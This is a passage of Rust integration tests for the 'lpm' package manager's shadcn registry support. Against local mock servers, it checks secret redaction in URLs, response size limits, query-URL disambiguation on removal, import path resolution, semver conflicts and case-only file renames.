                "path": "ui/dup-leaf.tsx",
                "type": "registry:ui",
                "content": "export const DupLeaf = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    let dup_deps = vec![format!("{}/r/dup-leaf.json", shadcn_server.uri()); 200];
    Mock::given(method("GET"))
        .and(path("/r/dup-root.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dup-root",
            "type": "registry:ui",
            "registryDependencies": dup_deps,
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let fat_out = lpm(&project)
        .args([
            "add",
            &format!("{}/r/fat-root.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!fat_out.status.success());
    assert!(
        String::from_utf8_lossy(&fat_out.stderr).contains("maximum total response size"),
        "{}",
        String::from_utf8_lossy(&fat_out.stderr)
    );

    lpm(&project)
        .args([
            "add",
            &format!("{}/r/dup-root.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
}

#[tokio::test]
async fn shadcn_non_ascii_and_percent_path_secrets_encode_cleanly_and_scrub_on_redirect() {
    let shadcn_server = MockServer::start().await;

    // 1. UTF-8 non-ASCII secret `café-secret` must arrive as `/vault/caf%C3%A9-secret/a.json` (NO mojibake).
    Mock::given(method("GET"))
        .and(path("/vault/caf%C3%A9-secret/a.json"))
        .respond_with(
            ResponseTemplate::new(302)
                .insert_header("location", "/vault/caf%c3%a9-secret/final-a.json"),
        )
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/caf%c3%a9-secret/final-a.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "a",
            "type": "registry:ui",
            "files": [{
                "path": "ui/a.tsx",
                "type": "registry:ui",
                "content": "export const A = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Literal `%20` + `?` secret `tok%20a?b` must arrive as `/vault/tok%2520a%3Fb/b.json` and scrub cleanly.
    Mock::given(method("GET"))
        .and(path("/vault/tok%2520a%3Fb/b.json"))
        .respond_with(
            ResponseTemplate::new(302)
                .insert_header("location", "/vault/tok%2520a%3fb/final-b.json"),
        )
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/tok%2520a%3fb/final-b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [{
                "path": "ui/b.tsx",
                "type": "registry:ui",
                "content": "export const B = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // 3. Dot-segment secret `ab/./cd` normalized to `ab/cd` must also scrub.
    Mock::given(method("GET"))
        .and(path("/vault/ab/cd/c.json"))
        .respond_with(
            ResponseTemplate::new(302).insert_header("location", "/vault/ab/cd/final-c.json"),
        )
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/ab/cd/final-c.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "c",
            "type": "registry:ui",
            "files": [{
                "path": "ui/c.tsx",
                "type": "registry:ui",
                "content": "export const C = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@priv": format!("{}/vault/${{PRIV_TOK}}/{{name}}.json", shadcn_server.uri())
        }),
    );
    let port = shadcn_server.address().port();
    let allow_flag = format!("127.0.0.1:{port}:PRIV_TOK");

    for (item, secret, forbidden) in [
        ("@priv/a", "café-secret", "caf%c3%a9-secret"),
        ("@priv/b", "tok%20a?b", "tok%2520a"),
        ("@priv/c", "ab/./cd", "ab/cd"),
    ] {
        let out = lpm(&project)
            .env("PRIV_TOK", secret)
            .args([
                "add",
                item,
                "--allow-registry-env",
                &allow_flag,
                "--yes",
                "--no-install-deps",
                "--no-skills",
                "--json",
            ])
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "failed for {item}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        let sources = project.read_file("lpm-sources.json");
        assert!(!sources.contains(secret), "raw secret leaked: {sources}");
        assert!(
            !sources
                .to_ascii_lowercase()
                .contains(&forbidden.to_ascii_lowercase()),
            "encoded secret '{forbidden}' leaked in lpm-sources.json: {sources}"
        );
    }
}

#[tokio::test]
async fn shadcn_url_remove_handles_download_pair_repeated_base_matching_stem_and_json_query_dispatch()
 {
    let shadcn_server = MockServer::start().await;

    // Pair 1: /download (base) + /download?version=1 (card)
    Mock::given(method("GET"))
        .and(path("/download"))
        .and(query_param("version", "1"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dl-card",
            "type": "registry:ui",
            "files": [{ "path": "ui/dl-card.tsx", "type": "registry:ui", "content": "export const D = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/download"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dl-base",
            "type": "registry:ui",
            "files": [{ "path": "ui/dl-base.tsx", "type": "registry:ui", "content": "export const B = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Pair 2: /api (base) + /api?name=card
    Mock::given(method("GET"))
        .and(path("/api"))
        .and(query_param("name", "card"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "files": [{ "path": "ui/api-card.tsx", "type": "registry:ui", "content": "export const C = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "api-base",
            "type": "registry:ui",
            "files": [{ "path": "ui/api-base.tsx", "type": "registry:ui", "content": "export const A = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Case 3: /card?name=card (basename equals item name)
    Mock::given(method("GET"))
        .and(path("/card"))
        .and(query_param("name", "card"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "files": [{ "path": "ui/same-stem.tsx", "type": "registry:ui", "content": "export const S = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Case 4: /api.json?name=card and /api.json?name=button (`.json` query dispatch)
    Mock::given(method("GET"))
        .and(path("/api.json"))
        .and(query_param("name", "card"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "files": [{ "path": "ui/json-card.tsx", "type": "registry:ui", "content": "export const JC = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api.json"))
        .and(query_param("name", "button"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{ "path": "ui/json-btn.tsx", "type": "registry:ui", "content": "export const JB = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    // 1. Add /download and /download?version=1; removing /download?version=1
    //    must FAIL listing both `/download` and `/download#dl-card` instead of
    //    silently deleting either item, while `/download#dl-card` removes only
    //    the card and leaves `/download` intact.
    let dl_base = format!("{}/download", shadcn_server.uri());
    let dl_v1 = format!("{dl_base}?version=1");
    lpm(&project)
        .args(["add", &dl_base, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&project)
        .args(["add", &dl_v1, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    let ambiguous_dl = lpm(&project).args(["remove", &dl_v1]).output().unwrap();
    assert!(
        !ambiguous_dl.status.success(),
        "removing non-named query URL when both bare and fragment exist must error"
    );
    let ambiguous_err = String::from_utf8_lossy(&ambiguous_dl.stderr);
    assert!(
        ambiguous_err.contains(&dl_base) && ambiguous_err.contains(&format!("{dl_base}#dl-card")),
        "ambiguity error must list both bare and fragment keys, got: {ambiguous_err}"
    );
    assert!(project.file_exists("src/components/ui/dl-base.tsx"));
    assert!(project.file_exists("src/components/ui/dl-card.tsx"));
    lpm(&project)
        .args(["remove", &format!("{dl_base}#dl-card")])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/dl-card.tsx"));
    assert!(
        project.file_exists("src/components/ui/dl-base.tsx"),
        "removing /download#dl-card must not delete separate bare /download"
    );

    // 2. Add /api and /api?name=card; removing /api TWICE must NOT delete /api#card.
    let api_base = format!("{}/api", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &api_base,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            &format!("{api_base}?name=card"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project).args(["remove", &api_base]).assert().success();
    assert!(!project.file_exists("src/components/ui/api-base.tsx"));
    let second_rm = lpm(&project).args(["remove", &api_base]).output().unwrap();
    assert!(
        !second_rm.status.success(),
        "second remove /api should list /api#card instead of deleting it"
    );
    assert!(
        project.file_exists("src/components/ui/api-card.tsx"),
        "second remove /api must never delete /api#card"
    );

    // 3. /card?name=card can be removed with the identical URL.
    let card_same = format!("{}/card?name=card", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &card_same,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/same-stem.tsx"));
    lpm(&project)
        .args(["remove", &card_same])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/same-stem.tsx"));

    // 4. `/api.json?name=card` then `/api.json?name=button` keep distinct keys and files.
    let api_json = format!("{}/api.json", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &format!("{api_json}?name=card"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            &format!("{api_json}?name=button"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/json-card.tsx"));
    assert!(project.file_exists("src/components/ui/json-btn.tsx"));
    lpm(&project)
        .args(["remove", &format!("{api_json}?name=card")])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/json-card.tsx"));
    assert!(project.file_exists("src/components/ui/json-btn.tsx"));
}

#[tokio::test]
async fn shadcn_tsconfig_baseurl_not_double_applied_and_custom_registry_namespace_hits_graph_dest()
{
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/child.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "child",
            "type": "registry:ui",
            "files": [{
                "path": "child.tsx",
                "type": "registry:ui",
                "content": "export const Child = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/parent.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "parent",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/child.json", shadcn_server.uri())],
            "files": [{
                "path": "ui/parent.tsx",
                "type": "registry:ui",
                "content": "import { Child } from \"@/registry/acme/ui/child\";\nexport const Parent = () => Child;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // 1. `baseUrl: "src"` + `"@/*": ["../*"]` + `--path src/widgets` must emit `@/src/widgets/child`.
    let project_a = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    project_a.write_file(
        "tsconfig.json",
        r#"{"compilerOptions":{"baseUrl":"src","paths":{"@/*":["../*"]}}}"#,
    );
    lpm(&project_a)
        .args([
            "add",
            &format!("{}/r/parent.json", shadcn_server.uri()),
            "--path",
            "src/widgets",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let parent_a = project_a.read_file("src/widgets/parent.tsx");
    assert!(
        parent_a.contains(r#"from "@/src/widgets/child""#),
        "baseUrl must not be applied twice; expected @/src/widgets/child, got: {parent_a}"
    );

    // 2. `baseUrl: "src"` + `"@/*": ["*"]` + `[add.paths] ui = "src/widgets"` must emit `@/widgets/child`.
    let project_b = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    project_b.write_file(
        "tsconfig.json",
        r#"{"compilerOptions":{"baseUrl":"src","paths":{"@/*":["*"]}}}"#,
    );
    project_b.write_file("lpm.toml", "[add.paths]\nui = \"src/widgets\"\n");
    lpm(&project_b)
        .args([
            "add",
            &format!("{}/r/parent.json", shadcn_server.uri()),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let parent_b = project_b.read_file("src/widgets/parent.tsx");
    assert!(
        parent_b.contains(r#"from "@/widgets/child""#),
        "expected @/widgets/child with baseUrl=src and @/*->*, got: {parent_b}"
    );

    // 3. `@/registry/acme/ui/child` under `--path custom-ui` (outside `~/* -> ./src/*`) must emit `./child`.
    let project_c = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_c, json!({}));
    lpm(&project_c)
        .args([
            "add",
            &format!("{}/r/parent.json", shadcn_server.uri()),
            "--path",
            "custom-ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let parent_c = project_c.read_file("custom-ui/parent.tsx");
    assert!(
        parent_c.contains(r#"from "./child""#),
        "arbitrary @/registry/acme/ui/child must resolve to in-graph ./child, got: {parent_c}"
    );
}

#[tokio::test]
async fn shadcn_shared_transitive_preserves_slot_paths_partial_semver_and_deep_css_stay_bounded() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/btn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "btn",
            "type": "registry:ui",
            "files": [{ "path": "ui/btn.tsx", "type": "registry:ui", "content": "export const Btn = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    for parent in ["p1", "p2"] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{parent}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": parent,
                "type": "registry:ui",
                "registryDependencies": ["@t/btn"],
                "files": [{
                    "path": format!("ui/{parent}.tsx"),
                    "type": "registry:ui",
                    "content": format!("import {{ Btn }} from \"@/components/ui/btn\";\nexport const {parent} = () => Btn;\n")
                }]
            })))
            .mount(&shadcn_server)
            .await;
    }

    // Partial tilde conflict test in BOTH orders (`~1.0.0`, `~1`, `1.5.0` MUST fail).
    Mock::given(method("GET"))
        .and(path("/r/tilde-bad-1.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "tilde-bad-1",
            "type": "registry:ui",
            "dependencies": ["zod@~1.0.0", "zod@~1", "zod@1.5.0"],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/tilde-bad-2.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "tilde-bad-2",
            "type": "registry:ui",
            "dependencies": ["zod@~1", "zod@~1.0.0", "zod@1.5.0"],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/zero-ok.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "zero-ok",
            "type": "registry:ui",
            "dependencies": ["left-pad@^0.0.3", "left-pad@^0"],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    // 80-level nested CSS object with large leaf string.
    let mut nested_css = serde_json::Value::String("a".repeat(200_000));
    for i in 0..80 {
        let mut obj = serde_json::Map::new();
        obj.insert(format!(".level-{i}"), nested_css);
        nested_css = serde_json::Value::Object(obj);
    }
    let mut top_css = serde_json::Map::new();
    top_css.insert("@layer base".to_string(), nested_css);
    Mock::given(method("GET"))
        .and(path("/r/deep-css.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "deep-css",
            "type": "registry:ui",
            "css": top_css,
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: shared transitive preserves remembered `slotPaths` even after `[add.paths]` changes.
    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&project)
        .args(["add", "@t/p1", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/btn.tsx"));

    project.write_file("lpm.toml", "[add.paths]\nui = \"src/widgets\"\n");
    lpm(&project)
        .args([
            "add",
            "@t/p2",
            "--path",
            "custom-ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(
        project.file_exists("src/components/ui/btn.tsx"),
        "shared transitive btn must remain in its remembered slotPaths directory"
    );
    assert!(!project.file_exists("src/widgets/btn.tsx"));

    // Part B: partial tilde/caret merging uses exact half-open intervals.
    for route in ["/r/tilde-bad-1.json", "/r/tilde-bad-2.json"] {
        let out = lpm(&project)
            .args([
                "add",
                &format!("{}{route}", shadcn_server.uri()),
                "--yes",
                "--dry-run",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            !out.status.success(),
            "{route} must reject 1.5.0 against ~1.0.0"
        );
    }
    lpm(&project)
        .args([
            "add",
            &format!("{}/r/zero-ok.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-skills",
        ])
        .assert()
        .success();

    // Part C: deeply nested CSS renders quickly without cloning amplification.
    lpm(&project)
        .args([
            "add",
            &format!("{}/r/deep-css.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
}

#[tokio::test]
async fn shadcn_query_url_disambiguation_separates_matching_stem_named_query_and_token_pair() {
    let shadcn_server = MockServer::start().await;

    // Pair A: `/api.json` (returns `default`) + `/api.json?name=api` (returns `api`, same as stem!).
    Mock::given(method("GET"))
        .and(path("/api.json"))
        .and(query_param("name", "api"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "api",
            "type": "registry:ui",
            "files": [{ "path": "ui/api-named.tsx", "type": "registry:ui", "content": "export const ApiNamed = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "default",
            "type": "registry:ui",
            "files": [{ "path": "ui/api-default.tsx", "type": "registry:ui", "content": "export const ApiDefault = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Pair B: `/button.json?token=sample` (returns `button` -> bare) + `/button.json?name=card` (`#card`).
    Mock::given(method("GET"))
        .and(path("/button.json"))
        .and(query_param("name", "card"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "files": [{ "path": "ui/btn-card.tsx", "type": "registry:ui", "content": "export const BtnCard = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{ "path": "ui/btn-base.tsx", "type": "registry:ui", "content": "export const BtnBase = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let api_base = format!("{}/api.json", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &api_base,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            &format!("{api_base}?name=api"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(
        project.file_exists("src/components/ui/api-default.tsx"),
        "/api.json?name=api must not overwrite bare /api.json"
    );
    assert!(project.file_exists("src/components/ui/api-named.tsx"));
    let sources: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    assert!(sources["packages"].get(&api_base).is_some());
    assert!(sources["packages"].get(format!("{api_base}#api")).is_some());

    let btn_base = format!("{}/button.json", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &format!("{btn_base}?token=sample"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            &format!("{btn_base}?name=card"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // Removing `/button.json?token=sample` must refuse with both candidates, never deleting `card`.
    let out = lpm(&project)
        .args(["remove", &format!("{btn_base}?token=sample")])
        .output()
        .unwrap();
    assert!(!out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains(&btn_base) && stderr.contains(&format!("{btn_base}#card")),
        "expected both candidates in error, got: {stderr}"
    );
    assert!(project.file_exists("src/components/ui/btn-base.tsx"));
    assert!(project.file_exists("src/components/ui/btn-card.tsx"));
}

#[tokio::test]
async fn shadcn_dot_segment_secrets_with_special_chars_and_echoed_dep_urls_stay_redacted() {
    let shadcn_server = MockServer::start().await;

    // 1. Secret `ab/./café?x#y` collapses dot-segments lexically without
    //    truncating at `?`/`#` and scrubs both uppercase and lowercase percent-hex.
    Mock::given(method("GET"))
        .and(path("/vault/ab/caf%C3%A9%3Fx%23y/a.json"))
        .respond_with(
            ResponseTemplate::new(302)
                .insert_header("location", "/vault/ab/caf%c3%a9%3fx%23y/final-a.json"),
        )
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/ab/caf%c3%a9%3fx%23y/final-a.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "a",
            "type": "registry:ui",
            "files": [{ "path": "ui/a.tsx", "type": "registry:ui", "content": "export const A = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Secret `a?foo/bar` (contains `?` before `/` and NO dot-segment) must
    //    NOT over-redact unrelated `/a` path segments in URLs.
    Mock::given(method("GET"))
        .and(path("/vault/a%3Ffoo/bar/b.json"))
        .respond_with(ResponseTemplate::new(302).insert_header("location", "/vault/a/final-b.json"))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/a/final-b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [{ "path": "ui/b.tsx", "type": "registry:ui", "content": "export const B = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 3. Path secret echoed inside an absolute `registryDependencies` URL is scrubbed
    //    from `lpm-sources.json` keys, origin URLs, `requiredBy`, and JSON output.
    let echoed_child_url = format!("{}/vault/echo-secret-999/child.json", shadcn_server.uri());
    Mock::given(method("GET"))
        .and(path("/vault/echo-secret-999/parent.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "parent",
            "type": "registry:ui",
            "registryDependencies": [echoed_child_url],
            "files": [{ "path": "ui/parent.tsx", "type": "registry:ui", "content": "export const P = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/echo-secret-999/child.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "child",
            "type": "registry:ui",
            "files": [{ "path": "ui/child.tsx", "type": "registry:ui", "content": "export const C = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@priv": format!("{}/vault/${{PRIV_TOK}}/{{name}}.json", shadcn_server.uri())
        }),
    );
    let port = shadcn_server.address().port();
    let allow_flag = format!("127.0.0.1:{port}:PRIV_TOK");

    // Case 1: dot-segment + UTF-8 + ? + #
    let out1 = lpm(&project)
        .env("PRIV_TOK", "ab/./café?x#y")
        .args([
            "add",
            "@priv/a",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        out1.status.success(),
        "{}",
        String::from_utf8_lossy(&out1.stderr)
    );
    let sources1 = project.read_file("lpm-sources.json");
    assert!(
        !sources1.to_ascii_lowercase().contains("caf%c3%a9"),
        "dot-segment UTF-8 secret leaked in lpm-sources.json: {sources1}"
    );
    assert!(
        !String::from_utf8_lossy(&out1.stdout)
            .to_ascii_lowercase()
            .contains("caf%c3%a9"),
        "dot-segment UTF-8 secret leaked in stdout"
    );

    // Case 2: `a?foo/bar` must NOT corrupt `/vault/a/final-b.json` into `/vault/<redacted>/final-b.json`
    let out2 = lpm(&project)
        .env("PRIV_TOK", "a?foo/bar")
        .args([
            "add",
            "@priv/b",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        out2.status.success(),
        "{}",
        String::from_utf8_lossy(&out2.stderr)
    );
    let sources2 = project.read_file("lpm-sources.json");
    assert!(
        sources2.contains("/vault/a/final-b.json"),
        "unrelated /a segment must not be over-redacted: {sources2}"
    );

    // Case 3: echoed secret in absolute `registryDependencies` URL is rejected
    // before fetching and never leaks into stdout, stderr, or `lpm-sources.json`.
    let out3 = lpm(&project)
        .env("PRIV_TOK", "echo-secret-999")
        .args([
            "add",
            "@priv/parent",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        !out3.status.success(),
        "transitive URL echoing resolved secret must be rejected: {}",
        String::from_utf8_lossy(&out3.stdout)
    );
    let sources3 = project.read_file("lpm-sources.json");
    let stdout3 = String::from_utf8_lossy(&out3.stdout);
    let stderr3 = String::from_utf8_lossy(&out3.stderr);
    assert!(
        !sources3.contains("echo-secret-999"),
        "echoed path secret leaked in lpm-sources.json: {sources3}"
    );
    assert!(
        !stdout3.contains("echo-secret-999") && !stderr3.contains("echo-secret-999"),
        "echoed path secret leaked in output: stdout={stdout3} stderr={stderr3}"
    );
}

#[tokio::test]
async fn shadcn_unicode_case_only_rename_deleted_backup_migration_and_failed_install_rollback() {
    let shadcn_server = MockServer::start().await;

    // Item 1: Unicode case-only rename (`Übersicht.tsx` -> `übersicht.tsx`).
    Mock::given(method("GET"))
        .and(path("/r/uni.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "uni",
            "type": "registry:ui",
            "files": [{ "path": "ui/Übersicht.tsx", "type": "registry:ui", "content": "export const U = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/uni.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "uni",
            "type": "registry:ui",
            "files": [{ "path": "ui/übersicht.tsx", "type": "registry:ui", "content": "export const U = 2;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Item 2: Overwritten `Button.tsx` deleted before rename to `button.tsx`.
    Mock::given(method("GET"))
        .and(path("/r/delcase.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "delcase",
            "type": "registry:ui",
            "files": [{ "path": "ui/Button.tsx", "type": "registry:ui", "content": "export const B = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/delcase.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "delcase",
            "type": "registry:ui",
            "files": [{ "path": "ui/button.tsx", "type": "registry:ui", "content": "export const B = 2;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Item 3: Case-only rename with content change + failing npm dep to verify rollback casing.
    Mock::given(method("GET"))
        .and(path("/r/rollcase.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "rollcase",
            "type": "registry:ui",
            "files": [{ "path": "ui/Panel.tsx", "type": "registry:ui", "content": "export const Panel = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/rollcase.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "rollcase",
            "type": "registry:ui",
            "dependencies": ["definitely-missing-rollback-dep@1.0.0"],
            "files": [{ "path": "ui/panel.tsx", "type": "registry:ui", "content": "export const Panel = 2;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 1. Unicode case-only rename preserves file and updates casing cleanly.
    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));
    let uni_url = format!("{}/r/uni.json", shadcn_server.uri());
    lpm(&project)
        .args(["add", &uni_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&project)
        .args(["add", &uni_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert_eq!(
        project.read_file("src/components/ui/übersicht.tsx"),
        "export const U = 2;\n"
    );

    // 2. Deleted pre-rename file migrates overwrite backup cleanly with dry-run parity.
    let project_del = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_del, json!({}));
    project_del.write_file(
        "src/components/ui/Button.tsx",
        "export const UserOrig = 1;\n",
    );
    let del_url = format!("{}/r/delcase.json", shadcn_server.uri());
    lpm(&project_del)
        .args([
            "add",
            &del_url,
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::remove_file(project_del.path().join("src/components/ui/Button.tsx")).unwrap();

    let case_insensitive_del = lpm_common::project_git::directory_ignores_case(project_del.path());
